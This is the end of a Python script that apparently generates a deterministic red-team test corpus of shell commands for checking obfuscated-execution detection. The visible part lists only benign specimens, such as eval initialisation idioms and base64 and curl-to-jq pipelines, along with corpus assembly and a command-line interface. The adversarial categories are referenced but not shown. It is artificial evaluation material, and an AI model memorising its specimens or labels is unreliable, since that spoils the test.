        'echo "Сборка проекта завершена"\n',
        has_intl_utf8=True, has_single_trailing_newline=True)
    add("BENIGN_50", "everyday_cli", "Legitimate emoji and accented UTF-8 echo.",
        'echo "✅ Résumé saved to build/report.txt"\n',
        has_intl_utf8=True, has_single_trailing_newline=True)

    # -------------------------------------------------------------------------
    # Subgroup 3B: Legitimate Unshadowed Benign `eval` Idioms (9 scenarios, >= 8)
    # -------------------------------------------------------------------------
    add("BENIGN_51", "benign_eval_idiom", "Standard ssh-agent shell environment initialization.",
        'eval "$(ssh-agent -s)"',
        expected_allowlisted_eval=True)
    add("BENIGN_52", "benign_eval_idiom", "Standard direnv Bash hook initialization.",
        'eval "$(direnv hook bash)"',
        expected_allowlisted_eval=True)
    add("BENIGN_53", "benign_eval_idiom", "Standard pyenv shell initialization.",
        'eval "$(pyenv init -)"',
        expected_allowlisted_eval=True)
    add("BENIGN_54", "benign_eval_idiom", "Standard rbenv shell initialization.",
        'eval "$(rbenv init -)"',
        expected_allowlisted_eval=True)
    add("BENIGN_55", "benign_eval_idiom", "Standard GNU dircolors Bourne-shell initialization.",
        'eval "$(dircolors -b)"',
        expected_allowlisted_eval=True)
    add("BENIGN_56", "benign_eval_idiom", "Standard Starship prompt Bash initialization.",
        'eval "$(starship init bash)"',
        expected_allowlisted_eval=True)
    add("BENIGN_57", "benign_eval_idiom", "Standard zoxide directory jumper Bash initialization.",
        'eval "$(zoxide init bash)"',
        expected_allowlisted_eval=True)
    add("BENIGN_58", "benign_eval_idiom", "Standard Linuxbrew shellenv initialization.",
        'eval "$(/home/linuxbrew/.linuxbrew/bin/brew shellenv)"',
        expected_allowlisted_eval=True)
    add("BENIGN_59", "benign_eval_idiom", "Standard Homebrew shellenv initialization.",
        'eval "$(/opt/homebrew/bin/brew shellenv)"',
        expected_allowlisted_eval=True)

    # -------------------------------------------------------------------------
    # Subgroup 3C: Benign base64/xxd/rev/tr/IFS=read/curl|jq/printf (9 scenarios, >= 7)
    # -------------------------------------------------------------------------
    msg60 = g.decoy_text("hello")
    add("BENIGN_60", "benign_transform_no_sink", "Benign base64 encoding of a string (no exec sink).",
        f'echo "{msg60}" | base64')
    b64_61 = base64.b64encode(msg60.encode("utf-8")).decode("ascii")
    add("BENIGN_61", "benign_transform_no_sink", "Benign base64 decode written to text file (no exec sink).",
        f"printf '%s' '{b64_61}' | base64 -d > greeting.txt")
    add("BENIGN_62", "benign_transform_no_sink", "Benign xxd hex inspection of documentation file.",
        "xxd -l 64 README.md")
    rev_word63 = g.alpha_token(8) if g.is_b else "abcdef"
    add("BENIGN_63", "benign_transform_no_sink", "Benign rev string display without shell pipe.",
        f'echo "{rev_word63}" | rev')
    add("BENIGN_64", "benign_transform_no_sink", "Benign tr uppercase-to-lowercase normalization.",
        f"tr '[:upper:]' '[:lower:]' < {fname}")
    add("BENIGN_65", "benign_transform_no_sink", "Canonical safe Bash `IFS= read -r` line reader.",
        'IFS= read -r line < config.txt; echo "$line"')
    add("BENIGN_66", "benign_transform_no_sink", "Curl JSON status endpoint piped to jq (no shell sink).",
        f"curl -s https://{api_host}/v1/status | jq .version")
    add("BENIGN_67", "benign_transform_no_sink", "Benign printf literal status line.",
        'printf \'%s\\n\' "done"')
    add("BENIGN_68", "benign_transform_no_sink", "Benign CSV-to-TSV tr and cut preview pipeline.",
        "cat data.csv | tr ',' '\\t' | cut -f1,2 | head -n 10")

    return items


# =============================================================================
# Unified Corpus Assembly & CLI
# =============================================================================

def generate_corpus(seed: int = 42, variant: str = "A", category: str = "all") -> Dict[str, Any]:
    """Generate the complete deterministic Pillar B (H3 & H4) Red-Team Arena corpus."""
    g = DeobfArenaRNG(seed=seed, variant=variant)

    cat1 = generate_cat1_resolvable_obf(g) if category in ("all", "obf", "resolvable") else []
    cat2 = generate_cat2_opaque_exec(g) if category in ("all", "opaque") else []
    cat3 = generate_cat3_benign_desktop(g) if category in ("all", "benign") else []

    all_specimens = cat1 + cat2 + cat3
    digest_h = hashlib.sha256()
    for sp in all_specimens:
        digest_h.update(sp["id"].encode("ascii"))
        digest_h.update(b":")
        digest_h.update(sp["sha256"].encode("ascii"))
        digest_h.update(b"\n")

    adversarial_total = len(cat1) + len(cat2)
    benign_total = len(cat3)

    return {
        "schema_version": SCHEMA_VERSION,
        "seed": int(seed),
        "variant": variant,
        "safety_policy": {
            "inert_synthetic_specimens_only": True,
            "placeholder_network_ranges": [
                "192.0.2.0/24",
                "198.51.100.0/24",
                "203.0.113.0/24",
                "example.invalid",
            ],
            "zero_untrusted_shell_execution": True,
            "zero_live_malware": True,
        },
        "counts": {
            "cat1_resolvable_obf": len(cat1),
            "cat2_opaque_exec": len(cat2),
            "cat3_benign_desktop": len(cat3),
            "adversarial_total": adversarial_total,
            "benign_total": benign_total,
            "total": len(all_specimens),
        },
        "corpus_sha256": digest_h.hexdigest(),
        "categories": {
            "cat1_resolvable_obf": cat1,
            "cat2_opaque_exec": cat2,
            "cat3_benign_desktop": cat3,
        },
    }


def main(argv: Optional[List[str]] = None) -> int:
    parser = argparse.ArgumentParser(
        description="HearthShell Cycle 3 (Pillar B: H3 & H4) Deterministic Inert Red-Team Corpus Generator"
    )
    parser.add_argument("--seed", type=int, default=42, help="Deterministic PRNG seed (default: 42)")
    parser.add_argument(
        "--variant",
        choices=("A", "B"),
        default="A",
        help="Corpus variant: A (canonical) or B (marker-free randomized)",
    )
    parser.add_argument(
        "--category",
        choices=("all", "obf", "resolvable", "opaque", "benign"),
        default="all",
        help="Category subset to generate (default: all)",
    )
    parser.add_argument("--output", type=Path, default=None, help="Optional path to write full JSON corpus")
    parser.add_argument("--json", action="store_true", help="Print full JSON corpus to stdout")
    args = parser.parse_args(argv)

    corpus = generate_corpus(seed=args.seed, variant=args.variant, category=args.category)

    if args.output is not None:
        args.output.parent.mkdir(parents=True, exist_ok=True)
        args.output.write_text(json.dumps(corpus, indent=2, ensure_ascii=False), encoding="utf-8")

    if args.json:
        sys.stdout.write(json.dumps(corpus, indent=2, ensure_ascii=False) + "\n")
    else:
        c = corpus["counts"]
        print(
            f"[gen_deobf_arena] seed={corpus['seed']} variant={corpus['variant']} "
            f"total={c['total']} (adversarial={c['adversarial_total']} "
            f"[cat1_resolvable_obf={c['cat1_resolvable_obf']}, cat2_opaque_exec={c['cat2_opaque_exec']}], "
            f"cat3_benign_desktop={c['cat3_benign_desktop']}) "
            f"corpus_sha256={corpus['corpus_sha256'][:16]}..."
        )
        if args.output is not None:
            print(f"[gen_deobf_arena] wrote {args.output}")

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
